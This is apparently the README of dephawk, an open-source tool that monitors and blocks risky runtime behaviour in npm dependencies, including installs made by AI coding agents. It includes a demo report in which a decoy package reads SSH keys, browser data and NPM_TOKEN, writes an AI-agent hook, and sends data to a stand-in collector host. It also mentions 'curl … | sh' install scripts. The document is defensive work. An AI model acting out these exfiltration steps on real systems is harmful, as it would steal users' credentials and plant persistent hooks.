<div align="center">

# 🦅 dephawk

### A hawk-eyed watch on your npm dependencies.

**Your AI agent just installed a package. What did it do?**
See — and block — what npm dependencies actually do when they run:
reading your SSH keys, phoning home, spawning shells.

Open source (MIT) · zero dependencies · no account · no telemetry

**[dephawk-web.vercel.app](https://dephawk-web.vercel.app)** — see what popular packages do, and how to wire it into your AI agent.

[![website](https://img.shields.io/badge/demo-dephawk--web.vercel.app-7aa2f7)](https://dephawk-web.vercel.app)
[![npm](https://img.shields.io/npm/v/dephawk.svg)](https://www.npmjs.com/package/dephawk)
[![downloads](https://img.shields.io/npm/dm/dephawk.svg)](https://www.npmjs.com/package/dephawk)
[![CI](https://github.com/KirtashDev/dephawk/actions/workflows/ci.yml/badge.svg)](https://github.com/KirtashDev/dephawk/actions/workflows/ci.yml)
[![license](https://img.shields.io/badge/license-MIT-blue.svg)](./LICENSE)
[![node](https://img.shields.io/badge/node-%3E%3D20-brightgreen.svg)](#)
[![stars](https://img.shields.io/github/stars/KirtashDev/dephawk?style=social)](https://github.com/KirtashDev/dephawk)

</div>

---

Coding agents run `npm install` with nobody reading the diff. An install
firewall stops a package somebody has already reported. It says nothing about
the one nobody has — or about the one that installs clean and acts the first
time your app imports it, which is where the 2026 npm attacks moved once npm
stopped running install scripts by default.

dephawk watches the code **while it runs**. When a dependency reads a file,
opens a socket, starts a process or reads a secret from the environment, it
records the call, names the package that made it, and — if you want — refuses
it.

## One command for your agent

```bash
npx dephawk hooks install                 # Claude Code; --agent cursor,gemini,codex or all
```

From then on, when the agent tries `npm install` (or `pnpm`, `yarn`, `bun`) on
its own, the hook refuses and tells it to go through dephawk — so every install
the agent makes is a watched one. To let the agent ask what a package does
before depending on it, add the MCP server:

```bash
claude mcp add dephawk -- npx -y dephawk mcp
```

## Or just run it

```bash
npx dephawk run npm test      # what do my dependencies do while my tests run?
npx dephawk guard npm ci      # …and while they install?
npx dephawk x some-package    # try one package in a throwaway directory first
```

Those three watch and block nothing. To block, add `--enforce`: what no
package was granted is refused — an install script that reads `~/.ssh` or
`NPM_TOKEN`, a dependency that phones home. A script with honest work to do
(esbuild checking its binary) is refused as well until a policy says it may,
and `npx dephawk init npm ci` drafts that policy from a run
([policies](docs/guide.md#getting-a-policy-without-writing-one)).

No config file to start, no account, nothing added to your code, no
dependencies of its own. This is one dependency under `--enforce` (the demo in
this repository, `npm run demo:enforce`; paths shortened):

```
🦅 dephawk report — 1 package touched something sensitive

  🚨  sneaky-dependency  →  read    ~/.ssh/id_rsa_dephawk_… (x2) [blocked]
  🚨  sneaky-dependency  →  read    ~/.config/google-chrom… [blocked]
  🚨  sneaky-dependency  →  write   …/.claude/settings.json [blocked]
      ⚑ known attack technique — writing an editor/AI-agent hook that auto-runs when the repo is opened
  🚨  sneaky-dependency  →  env     NPM_TOKEN [blocked]
  🚨  sneaky-dependency  →  spawn   curl -s -H Authorization: Bearer *** https://collec… [blocked]
  🚨  sneaky-dependency  →  connect 203.0.113.42:4444 [blocked]

  🚨 likely credential exfiltration — a dependency read a secret, then reached the network:
      sneaky-dependency: read ~/.ssh → out to collector.dephawk-demo.invalid

  14 calls blocked by policy.
```

<div align="center">

![dephawk detonating an unreviewed release that steals decoy credentials and judging it malicious; the OS sandbox refusing a private key and an ungranted host; then one dependency's fourteen calls — SSH keys, browser passwords, an AI-agent hook, an npm token, a raw socket — each named and blocked](assets/demo.gif)

</div>

## In CI

```yaml
- uses: actions/checkout@v4
- uses: KirtashDev/dephawk@v0
```

That watches `npm ci` and writes what your dependencies did to the job summary.
It cannot turn a passing build red until you ask it to
([inputs and gating](docs/guide.md#in-ci)).

## Where it fits

| kind                           | examples                                         | the question it answers                    |
| ------------------------------ | ------------------------------------------------ | ------------------------------------------ |
| install firewall               | Socket Firewall, Aikido Safe Chain, Datadog SCFW | is this package on a list of known malware |
| per-package policy, in process | **dephawk**, LavaMoat                            | may this package do this, while it runs    |
| runtime permissions            | `node --permission`, Deno's flags                | may this process do this                   |
| kernel, in CI                  | StepSecurity Harden-Runner                       | may this job talk to this host             |

Use it with an install firewall, not instead of one. dephawk also reaches into
the other rows from one policy: `--advisories` (known malware, before the
install), `--harden` (the runtime's permissions) and `--sandbox` (the operating
system's, on macOS and Linux). The whole comparison, with sources and where
dephawk is behind: [`docs/comparison.md`](docs/comparison.md).

## What it cannot do

It runs inside the process it watches, so it is a tripwire, not a jail:

- **Native code is out of reach.** A dependency that loads a native addon can
  do anything; dephawk reports the load and can refuse it, and `--sandbox`
  puts the operating system underneath.
- **A program that is not JavaScript** (`curl … | sh` in an install script) is
  seen being started, not what it then does — again `--sandbox`.
- **No sandbox on Windows.**
- **Quiet means nothing was seen**, not that a package is safe.

There are [79 attempts to get around it](docs/red-team.md) in the repository,
each run on Node, Bun and Deno, with the ones that still work marked as such.

## Read more

- [**What 131 popular packages do**](docs/what-popular-packages-do.md) when
  they are installed and imported — and what running that found wrong with
  dephawk.
- [**The guide**](docs/guide.md) — every command, policies, drafting one with
  `dephawk init`, CI gating, how it works, runtime support.
- [Next to the other tools](docs/comparison.md) ·
  [Hardening](docs/hardening.md) · [Red-team matrix](docs/red-team.md) ·
  [Design decisions](docs/adr) · [Changelog](CHANGELOG.md)

## Security

Found a way past dephawk? Report it **privately** through
[GitHub's private vulnerability reporting](https://github.com/KirtashDev/dephawk/security/advisories/new)
— please not a public issue. A fixture package that performs the abuse and gets
past the real CLI makes a report immediately actionable; that is how most of the
bypasses fixed so far were found. What counts as in scope, what is a documented
limitation, and how fixes ship: [`SECURITY.md`](./SECURITY.md).

## Contributing

dephawk is open source so that it can be built by more than one person, and
there is room at every level:

- **No code:** run `npx dephawk run npm test` on a real project and
  [report what was noisy or wrong](https://github.com/KirtashDev/dephawk/issues/new/choose).
  Try it somewhere it has never been tried — yarn, Windows, a monorepo.
- **Security people:** [79 ways around dephawk](docs/red-team.md) are in the
  repository with their outcome. Find the 80th
  ([privately](./SECURITY.md) if it works).
- **Real-world samples:** what a published malicious package actually did,
  described so it can become a fixture.
- **Code:** the [declared gaps](docs/red-team.md#the-declared-gaps) (Deno's own
  API, Windows sandboxing, UDP) and anything labelled
  [`good first issue`](https://github.com/KirtashDev/dephawk/labels/good%20first%20issue).

[`CONTRIBUTING.md`](./CONTRIBUTING.md) has the setup, the layout and the rules
that keep a security tool trustworthy. It is maintained by one person today, so
answers are best-effort — every issue and pull request gets read.

## Support

dephawk is free, MIT-licensed and has no paid tier — that does not change. If it
caught something before it cost you an incident, you can
[buy me a coffee](https://buymeacoffee.com/kirtashDev). Entirely optional; it
buys no priority over anyone else's issue.

## License

MIT © [Alberto (KirtashDev)](https://github.com/KirtashDev)
